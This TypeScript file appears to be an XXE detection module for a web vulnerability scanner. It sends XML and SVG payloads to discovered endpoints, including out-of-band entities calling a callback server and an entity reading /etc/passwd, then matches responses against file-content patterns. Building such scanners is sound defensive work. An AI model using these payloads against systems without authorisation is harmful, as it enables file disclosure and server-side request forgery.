import axios from 'axios';
import { DiscoveredPage } from '../../discovery/crawler';
import { CreateVulnerabilityInput } from '../../../db/models/vulnerability';
import { Scanner } from '../scannerRegistry';
import { CallbackServer, ensureCallbackServer } from '../../callback/callbackServer';

// XXE payloads — test for XML processing
const XXE_PAYLOADS = {
  // Out-of-band XXE (callback server)
  oob: (callbackUrl: string) => `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "${callbackUrl}">
]>
<root><data>&xxe;</data></root>`,

  // Error-based XXE
  error: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>`,

  // Parameter entity XXE
  param: (callbackUrl: string) => `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY % xxe SYSTEM "${callbackUrl}">
  %xxe;
]>
<root><data>test</data></root>`,

  // SVG XXE (common in file upload)
  svg: (callbackUrl: string) => `<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "${callbackUrl}">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>`,
};

// Signs that XXE worked (error-based)
const XXE_SUCCESS_PATTERNS = [
  /root:.*:0:0:/,           // /etc/passwd content
  /\[boot\]/i,              // /etc/fstab
  /\bwindows\b.*\bsystem32\b/i,
  /com\.sun\.org\.apache/i, // Java XML exception
  /javax\.xml\.parsers/i,
  /SAXParseException/i,
  /xml.*entity/i,
];

export const xxeScanner: Scanner = {
  name: 'xxe',

  async run(page: DiscoveredPage, authConfig?: Record<string, any>): Promise<CreateVulnerabilityInput[]> {
    const findings: CreateVulnerabilityInput[] = [];

    let callbackBaseUrl = '';
    try {
      callbackBaseUrl = await ensureCallbackServer();
    } catch { /* continue without OOB */ }

    const { CallbackServer: CS } = await import('../../callback/callbackServer');

    // ── 1. Test XML/SOAP endpoints ───────────────────────────────────────────
    // Look for endpoints that might accept XML
    const xmlEndpoints = [
      ...page.forms.filter(f =>
        f.action.includes('xml') || f.action.includes('soap') ||
        f.action.includes('api') || f.action.includes('import') ||
        f.action.includes('upload') || f.action.includes('parse')
      ).map(f => ({ url: f.action, method: f.method })),
      // Also test the page URL itself if it accepts POST
      { url: page.url, method: 'POST' },
    ];

    for (const endpoint of xmlEndpoints.slice(0, 5)) {
      // OOB test
      if (callbackBaseUrl) {
        const token = CS.createToken(endpoint.url, 'xml-body', page.url, 'xxe');
        const callbackUrl = `${callbackBaseUrl}/${token}`;

        for (const [payloadName, payloadFn] of [
          ['oob', XXE_PAYLOADS.oob],
          ['param', XXE_PAYLOADS.param],
        ] as const) {
          try {
            const xmlPayload = payloadFn(callbackUrl);
            await axios({
              method: endpoint.method.toLowerCase() as 'post' | 'get',
              url: endpoint.url,
              data: xmlPayload,
              headers: {
                'Content-Type': 'application/xml',
                'User-Agent': 'SecurityCopilot/1.0',
                ...(authConfig?.headers ?? {}),
              },
              timeout: 8_000, validateStatus: () => true,
            });

            await new Promise(r => setTimeout(r, 2000));

            if (CS.hasHit(token)) {
              findings.push({
                scanId: '',
                type: 'xxe',
                severity: 'critical',
                title: `XXE injection at ${endpoint.url} — OOB callback received`,
                rawEvidence: {
                  url: endpoint.url,
                  payloadType: payloadName,
                  callbackReceived: true,
                  callbackFrom: CS.getHits(token)[0]?.sourceIp,
                  detectionMethod: 'out-of-band',
                  impact: 'XML parser processes external entities — file read, SSRF, potential RCE',
                },
                cvssScore: 9.8,
                cweId: 'CWE-611',
              });
              break;
            }
          } catch { /* skip */ }
        }
      }

      // Error-based test
      try {
        const res = await axios({
          method: endpoint.method.toLowerCase() as 'post' | 'get',
          url: endpoint.url,
          data: XXE_PAYLOADS.error,
          headers: {
            'Content-Type': 'application/xml',
            'User-Agent': 'SecurityCopilot/1.0',
            ...(authConfig?.headers ?? {}),
          },
          timeout: 8_000, validateStatus: () => true,
        });

        const body = String(res.data ?? '');
        const hit = XXE_SUCCESS_PATTERNS.find(p => p.test(body));

        if (hit) {
          findings.push({
            scanId: '',
            type: 'xxe',
            severity: 'critical',
            title: `XXE injection at ${endpoint.url} — file content in response`,
            rawEvidence: {
              url: endpoint.url,
              payloadType: 'error-based',
              patternMatched: hit.toString(),
              snippet: body.slice(0, 500),
              detectionMethod: 'error-based',
            },
            cvssScore: 9.8,
            cweId: 'CWE-611',
          });
        }
      } catch { /* skip */ }
    }

    // ── 2. Test SVG/file upload endpoints ────────────────────────────────────
    const uploadForms = page.forms.filter(f =>
      f.inputs.some(i => i.type === 'file')
    );

    for (const form of uploadForms.slice(0, 2)) {
      if (!callbackBaseUrl) continue;

      const token = CS.createToken(form.action, 'file-upload', page.url, 'xxe');
      const svgPayload = XXE_PAYLOADS.svg(`${callbackBaseUrl}/${token}`);

      try {
        const formData = new FormData();
        const blob = new (require('buffer').Blob)([svgPayload], { type: 'image/svg+xml' });
        formData.append('file', blob, 'test.svg');

        await axios.post(form.action, formData, {
          headers: { 'User-Agent': 'SecurityCopilot/1.0', ...(authConfig?.headers ?? {}) },
          timeout: 10_000, validateStatus: () => true,
        });

        await new Promise(r => setTimeout(r, 3000));

        if (CS.hasHit(token)) {
          findings.push({
            scanId: '',
            type: 'xxe',
            severity: 'critical',
            title: `XXE via SVG file upload at ${form.action}`,
            rawEvidence: {
              formAction: form.action,
              payloadType: 'svg-upload',
              callbackReceived: true,
              detectionMethod: 'svg-xxe-oob',
            },
            cvssScore: 9.8,
            cweId: 'CWE-611',
          });
        }
      } catch { /* skip */ }
    }

    return findings;
  },
};
